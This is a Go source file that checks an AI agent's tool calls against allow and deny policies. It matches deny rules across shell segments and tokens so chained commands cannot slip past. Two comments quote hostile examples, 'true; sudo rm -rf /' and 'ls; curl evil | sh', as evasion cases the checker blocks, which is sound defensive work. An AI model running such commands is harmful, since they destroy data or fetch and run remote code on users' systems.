package tool

import (
	"encoding/json"
	"fmt"
	"io"
	"os"
	"regexp"
	"strings"

	"github.com/peterwwillis/zop/internal/config"
)

// WarningWriter receives policy diagnostics emitted once at load time.
// Tests can replace it to capture or discard warnings.
var WarningWriter io.Writer = os.Stderr

// PolicyChecker handles tool call validation against a policy.
type PolicyChecker struct {
	policy   config.ToolPolicy
	regexps  map[string]*regexp.Regexp // compiled pattern cache
	warnings []string                  // load-time diagnostics
}

// NewPolicyChecker creates a new PolicyChecker, precompiling every regex in
// the policy. An invalid pattern is reported here instead of silently making
// a rule inert at match time. Configuration mistakes that would otherwise be
// silent (for example an allow entry with no tool field) are reported once,
// here, rather than on every tool call.
func NewPolicyChecker(policy config.ToolPolicy) (*PolicyChecker, error) {
	pc := &PolicyChecker{policy: policy, regexps: make(map[string]*regexp.Regexp)}
	for _, list := range [][]config.ToolEntry{policy.DenyList, policy.AllowList} {
		for _, entry := range list {
			if err := pc.compileEntry(entry); err != nil {
				return nil, err
			}
		}
	}
	pc.checkEntries()
	return pc, nil
}

func (pc *PolicyChecker) compileEntry(entry config.ToolEntry) error {
	if err := pc.compile(entry.Regex); err != nil {
		return err
	}
	for _, pattern := range entry.RegexArray {
		if err := pc.compile(pattern); err != nil {
			return err
		}
	}
	return nil
}

// Warnings returns the diagnostics produced when the policy was loaded.
func (pc *PolicyChecker) Warnings() []string {
	out := make([]string, len(pc.warnings))
	copy(out, pc.warnings)
	return out
}

func (pc *PolicyChecker) warnf(format string, args ...any) {
	msg := fmt.Sprintf(format, args...)
	pc.warnings = append(pc.warnings, msg)
	fmt.Fprintf(WarningWriter, "Warning: tool policy: %s\n", msg)
}

// checkEntries reports allow entries that rely on the implicit run_command
// default. Such an entry can never grant an MCP tool (which must be named
// explicitly), so the MCP tool stays denied with no other hint.
func (pc *PolicyChecker) checkEntries() {
	for i, entry := range pc.policy.AllowList {
		if entry.Tool != "" {
			continue
		}
		msg := fmt.Sprintf("allow_list[%d] has no \"tool\" field and is treated as run_command; name MCP tools explicitly", i)
		if len(entry.Exact) == 0 && entry.Regex == "" && len(entry.RegexArray) == 0 {
			msg += " (it has no filters either, so it allows every run_command invocation)"
		}
		pc.warnf("%s", msg)
	}
}

func (pc *PolicyChecker) compile(pattern string) error {
	if pattern == "" {
		return nil
	}
	if _, ok := pc.regexps[pattern]; ok {
		return nil
	}
	re, err := regexp.Compile(pattern)
	if err != nil {
		return err
	}
	pc.regexps[pattern] = re
	return nil
}

// lookup returns the compiled pattern, or nil if it was not precompiled
// (callers treat that as "no match", failing closed).
func (pc *PolicyChecker) lookup(pattern string) *regexp.Regexp {
	if pattern == "" {
		return nil
	}
	return pc.regexps[pattern]
}

// IsAllowed checks if a tool call is allowed by the policy.
// toolName is the name of the tool being called.
// args is the JSON-encoded arguments string.
func (pc *PolicyChecker) IsAllowed(toolName string, args string) bool {
	if len(pc.policy.AllowList) == 0 {
		return false
	}

	// 1. Check DenyList (deny always trumps allow). Deny matching is done on
	// an expanded set of command forms so trivial shell shapeshifting ("true;
	// sudo rm -rf /") cannot evade a deny rule.
	for _, entry := range pc.policy.DenyList {
		if pc.matchesDeny(entry, toolName, args) {
			return false
		}
	}

	// 2. Check the allow list together with the tag filters. A matching entry
	// that carries a denied tag never grants access, but it must not stop the
	// scan: a later entry without denied tags can still grant the same call,
	// so the decision is made after every entry has been considered.
	allowed := false
	for _, entry := range pc.policy.AllowList {
		if !pc.matchesAllow(entry, toolName, args) {
			continue
		}
		if pc.hasDeniedTag(entry.Tags) {
			continue
		}
		// When AllowTags is set, an entry needs at least one allow tag.
		if len(pc.policy.AllowTags) > 0 && !pc.hasAllowedTag(entry.Tags) {
			continue
		}
		allowed = true
	}

	return allowed
}

// matches reports whether the entry targets toolName and applies the given
// match function to its filters.
func (pc *PolicyChecker) matches(entry config.ToolEntry, toolName string, args string, match func(command string, parts []string, rawArgs string) bool) bool {
	// If entry specifies a tool name, it must match.
	// If entry.Tool is empty, we assume it's for 'run_command' for backward compatibility.
	targetTool := entry.Tool
	if targetTool == "" {
		targetTool = "run_command"
	}
	if targetTool != toolName {
		return false
	}

	// If no filters are provided, the tool name match is sufficient.
	if len(entry.Exact) == 0 && entry.Regex == "" && len(entry.RegexArray) == 0 {
		return true
	}

	command := ""
	var parts []string

	// Special handling for 'run_command' to match against the 'command' argument.
	// For other tools (MCP), regex filters apply to the raw JSON arguments string.
	if toolName == "run_command" {
		var input struct {
			Command string `json:"command"`
		}
		if err := json.Unmarshal([]byte(args), &input); err != nil {
			return false
		}
		command = input.Command
		parts = pc.detokenize(command)
	}

	if len(entry.Exact) > 0 {
		if len(entry.Exact) == len(parts) {
			match := true
			for i, p := range parts {
				if p != entry.Exact[i] {
					match = false
					break
				}
			}
			if match {
				return true
			}
		}
	}

	if entry.Regex != "" && match(command, parts, args) {
		return true
	}

	if len(entry.RegexArray) > 0 {
		if len(entry.RegexArray) <= len(parts) {
			match := true
			for i, pattern := range entry.RegexArray {
				re := pc.lookup(pattern)
				if re == nil || !re.MatchString(parts[i]) {
					match = false
					break
				}
			}
			if match {
				return true
			}
		}
	}

	return false
}

// matchesAllow applies allow-list matching. For run_command a regex rule must
// match every shell segment of the command, not just the raw text, so an
// anchored rule such as ^ls cannot be stretched into "ls; curl evil | sh" by
// appending a command tail. Segments are the same units matchesDeny inspects.
// For other tools (MCP) the rule is matched against the raw JSON args.
func (pc *PolicyChecker) matchesAllow(entry config.ToolEntry, toolName string, args string) bool {
	return pc.matches(entry, toolName, args, func(command string, _ []string, rawArgs string) bool {
		re := pc.lookup(entry.Regex)
		if re == nil {
			return false
		}
		if toolName != "run_command" {
			return re.MatchString(rawArgs)
		}
		// A rule must cover the whole command line: every segment has to be
		// allowed on its own. A command with no recognisable segment (empty
		// string) fails closed.
		segments := splitShellSegments(command)
		if len(segments) == 0 {
			return false
		}
		for _, segment := range segments {
			if !re.MatchString(segment) {
				return false
			}
		}
		return true
	})
}

// matchesDeny applies deny-list matching against the raw command plus shell
// separator segments and individual tokens, so deny rules cannot be evaded by
// prefixing innocuous commands ("true; sudo ...") or quoting tricks.
func (pc *PolicyChecker) matchesDeny(entry config.ToolEntry, toolName string, args string) bool {
	return pc.matches(entry, toolName, args, func(command string, parts []string, rawArgs string) bool {
		re := pc.lookup(entry.Regex)
		if re == nil {
			return false
		}
		target := command
		if toolName != "run_command" {
			target = rawArgs
			if re.MatchString(target) {
				return true
			}
			return false
		}
		if re.MatchString(target) {
			return true
		}
		for _, segment := range splitShellSegments(target) {
			if re.MatchString(segment) {
				return true
			}
		}
		for _, part := range parts {
			if re.MatchString(part) {
				return true
			}
		}
		return false
	})
}

// splitShellSegments splits a command line on shell list separators
// (;, |, &, and newlines), including their doubled forms, trimming whitespace.
func splitShellSegments(command string) []string {
	segments := strings.FieldsFunc(command, func(r rune) bool {
		return r == ';' || r == '|' || r == '&' || r == '\n'
	})
	var out []string
	for _, s := range segments {
		s = strings.TrimSpace(s)
		if s != "" {
			out = append(out, s)
		}
	}
	return out
}

func (pc *PolicyChecker) hasDeniedTag(tags []string) bool {
	for _, t := range tags {
		for _, dt := range pc.policy.DenyTags {
			if t == dt {
				return true
			}
		}
	}
	return false
}

func (pc *PolicyChecker) hasAllowedTag(tags []string) bool {
	for _, t := range tags {
		for _, at := range pc.policy.AllowTags {
			if t == at {
				return true
			}
		}
	}
	return false
}

// detokenize handles simple shell-like splitting (quotes, spaces, and
// backslash escapes). An escaped quote is data, not a delimiter: `echo \"hi\"`
// tokenizes to [echo, "hi"] (quotes kept as literal characters).
func (pc *PolicyChecker) detokenize(s string) []string {
	var parts []string
	var current strings.Builder
	inQuote := false
	var quoteChar rune

	runes := []rune(s)
	for i := 0; i < len(runes); i++ {
		r := runes[i]
		switch {
		case !inQuote && r == '\\' && i+1 < len(runes):
			// Outside quotes a backslash escapes the next character.
			i++
			current.WriteRune(runes[i])
		case inQuote && quoteChar == '"' && r == '\\' && i+1 < len(runes):
			// Inside double quotes a backslash also escapes the next character.
			i++
			current.WriteRune(runes[i])
		case !inQuote && r == '\\':
			// Trailing backslash with nothing to escape: keep it literally.
			current.WriteRune(r)
		case (r == '"' || r == '\'') && !inQuote:
			inQuote = true
			quoteChar = r
		case inQuote && r == quoteChar:
			inQuote = false
		case !inQuote && r == ' ':
			if current.Len() > 0 {
				parts = append(parts, current.String())
				current.Reset()
			}
		default:
			current.WriteRune(r)
		}
	}
	if current.Len() > 0 {
		parts = append(parts, current.String())
	}
	return parts
}
